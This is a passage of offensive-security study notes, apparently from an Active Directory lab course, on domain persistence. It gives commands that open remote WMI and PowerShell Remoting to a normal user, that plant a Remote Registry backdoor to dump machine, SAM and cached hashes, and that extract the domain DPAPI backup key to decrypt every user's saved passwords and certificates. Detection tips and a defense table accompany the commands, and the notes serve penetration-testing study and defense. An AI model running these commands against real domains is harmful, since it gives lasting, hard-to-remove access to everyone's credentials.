*We change the SDDL of a remote access method on the DC in favor of an ordinary user (`student1`): **WMI** (the `root\cimv2` namespace + DCOM), **PSRemoting** (session configuration), or **Remote Registry** (DAMP → the DC$ hash → Silver Ticket). No group changes at all.*

### Understanding SDDL

```text
ace_type;ace_flags;rights;object_guid;inherit_object_guid;account_sid
EX: A;CI;CCDCLCSWRPWPRCWD;;;SID
```

📌 **Explanation:** `A` = Allow, and the rights are letters (such as `CC`=Create Child, `DC`=Delete Child, `SW`=Self Write, `RP`=Read Property, `WP`=Write Property, `WD`=Write DACL). The SID at the end = who gets the permission.

### Understanding the SID

```text
S-1-5-21-<DOMAIN_SID>-1114
 │ │ │                                        └── RID (1114)
 │ │ └── Domain identifier
 │ └── Identifier Authority (5 = NT Authority)
 └── Revision
```

📌 **The Identifier Authority:** `0`=Null, `1`=World (for example `S-1-1-0`=Everyone), `2`=Local, `3`=Creator, `5`=NT Authority.

### Remote WMI for non-admins

```powershell
# RACE – on the DC for the user student1
Set-RemoteWMI -SamAccountName student1 -ComputerName dcorp-dc -namespace 'root\cimv2' -Verbose
# remove
Set-RemoteWMI -SamAccountName student1 -ComputerName dcorp-dc -namespace 'root\cimv2' -Remove -Verbose

# test
Get-WmiObject -Class win32_operatingsystem -ComputerName dcorp-dc
```

### WinRM (PowerShell Remoting) for non-admins

```powershell
Set-RemotePSRemoting -SamAccountName student1 -ComputerName dcorp-dc -Verbose
Set-RemotePSRemoting -SamAccountName student1 -ComputerName dcorp-dc -Remove   # remove
```

⚠️ Unstable since the August 2020 patches.

### Pulling hashes remotely (Registry Backdoor – DAMP)

```powershell
# with admin rights on the DC: plant the backdoor for student1
Add-RemoteRegBackdoor -ComputerName dcorp-dc -Trustee student1 -Verbose

# then as student1 (an ordinary user): pull the hashes at any time
Get-RemoteMachineAccountHash -ComputerName dcorp-dc -Verbose      # the machine hash
Get-RemoteLocalAccountHash   -ComputerName dcorp-dc -Verbose      # the local SAM hashes
Get-RemoteCachedCredential   -ComputerName dcorp-dc -Verbose      # domain cached credentials
```

📌 **Explanation:** **DAMP** changes the ACL on the Remote Registry service and certain keys, letting an ordinary user read the hashes (machine, SAM, cached) remotely at any time.
🕵️ **Detection:** Monitor SDDL changes on remote services and the Remote Registry service, and any read of the SAM/SECURITY hives by a non-admin account.

---

# 1️⃣5️⃣ Domain DPAPI Backup Key

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSharpDPAPI-181717?logo=github)](https://github.com/GhostPack/SharpDPAPI)

## The idea

All DPAPI master keys of domain users are **also** encrypted with a single RSA key on the DC called the **Domain DPAPI Backup Key** (so a user who forgets their password can recover their data). So whoever holds that key can decrypt **the DPAPI data of any user in the domain**: browser passwords, cookies, certificates, saved credentials, KeePass protected with DPAPI...

☠️ **Why is it the strongest persistence?** Microsoft itself says there is **no officially supported way to change or rotate** this key on the DCs, so it stays valid **forever**, even after krbtgt and every password has changed.

![Domain DPAPI Backup Key](../images/diag-dpapi-backupkey.png)
*(1) Once, as DA: `SharpDPAPI backupkey` → a `.pvk` file → (2) later: copy the user's masterkey files + the blobs → (3) every masterkey has a copy encrypted with the backup key → (4) decrypt them → Credential Manager, Vault, browsers, certificates.*

## Extraction and use

```powershell
# with DA privileges – pulls the key from the DC (through LSA RPC)
SharpDPAPI.exe backupkey /nowrap
SharpDPAPI.exe backupkey /file:key.pvk            # saves it as a file

# afterwards (at any time): decrypt any user's data
SharpDPAPI.exe certificates /pvk:<backupkey_base64>
SharpDPAPI.exe credentials  /pvk:key.pvk
SharpDPAPI.exe triage       /pvk:key.pvk          # everything on the machine
SharpChrome.exe logins      /pvk:key.pvk          # Chrome / Edge passwords
```

📌 **Explanation:** `backupkey` gets the private key of the backup key (`G$BCKUPKEY_...`). After that, on any machine you reach (even as just local admin), you decrypt the master keys of **every** user who logged on to it, and use them to decrypt the blobs. Full DPAPI details are in the **Windows-Local-PrivEsc** note (DPAPI section).

🕵️ **OPSEC / Detection:** 🟡 The extraction itself is an `LsaRetrievePrivateData` request on the DC (it can be detected with Event 4662 on the `BCKUPKEY` object if auditing is enabled). Using it afterwards is **offline** and leaves no trace on the DC.

---

# 🛡️ Defense & Recovery

| Technique | Recovery / protection |
|---|---|
| **Golden / Diamond Ticket** | Change the `krbtgt` password **twice** (with a gap longer than the longest TGT lifetime). Once is not enough |
| **Silver Ticket** | Rotate service and machine account passwords, enable **PAC validation** and AES |
| **DSRM** | Rotate the DSRM password by hand, monitor `DsrmAdminLogonBehavior` |
| **Custom SSP / Skeleton Key** | **RunAsPPL** + **Credential Guard**, monitor `Security Packages` and DLL loads into LSASS |
| **DCShadow / SID History** | Monitor new DC registrations, check `sidHistory` regularly |
| **AdminSDHolder** | Reset the ACL to the default, monitor `adminCount=1` |
| **ACL / DCSync backdoor** | Audit replication rights on the domain root, MDI for DCSync |
| **Shadow Credentials** | Monitor `msDS-KeyCredentialLink` (Event 5136), keep Key Admins membership small |
| **Golden Certificate** | Protect the CA private key (HSM), monitor exports, renew the CA if it leaks |
| **Golden gMSA** | Protect the KDS root key as tier-0, monitor reads of it |
| **DPAPI Backup Key** | No official rotation → prevent DA access in the first place (tiering), and monitor reads of `BCKUPKEY` (Event 4662) |
| **Registry / WMI backdoors** | Audit the SDDL of remote services and the Remote Registry service |

> ☠️ **Important note:** after a full domain compromise, the **only guaranteed** way to get rid of all persistence is rebuilding the forest (or at least rotating **every** secret: krbtgt twice, service accounts, DSRM, the CA key, the KDS root key, and checking all ACLs, sidHistory and KeyCredentialLink). The DPAPI Domain Backup Keys in particular **cannot be changed**.

---

# 📚 References

- [The Hacker Recipes – Forged Tickets (golden / silver / diamond)](https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets)
- [HackTricks – Active Directory Methodology (Persistence)](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html)
- [HackTricks – Security Descriptors](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/security-descriptors.html)
- [Semperis – Golden gMSA Attack](https://www.semperis.com/blog/golden-gmsa-attack/)
- [Hacking Articles – Domain Persistence: Golden Certificate](https://www.hackingarticles.in/domain-persistence-golden-certificate-attack/)
- [MITRE ATT&CK T1649 – Steal or Forge Authentication Certificates](https://attack.mitre.org/techniques/T1649/)
- [adsecurity.org – Sneaky AD Persistence (AdminSDHolder)](https://adsecurity.org/?p=1906)
- [ired.team – Abuse AdminSDHolder for Domain Admin Persistence](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [GitHub – jwardsmith/Active-Directory-Exploitation (Rights Abuse)](https://github.com/jwardsmith/Active-Directory-Exploitation#rights-abuse-persistence-using-acls)

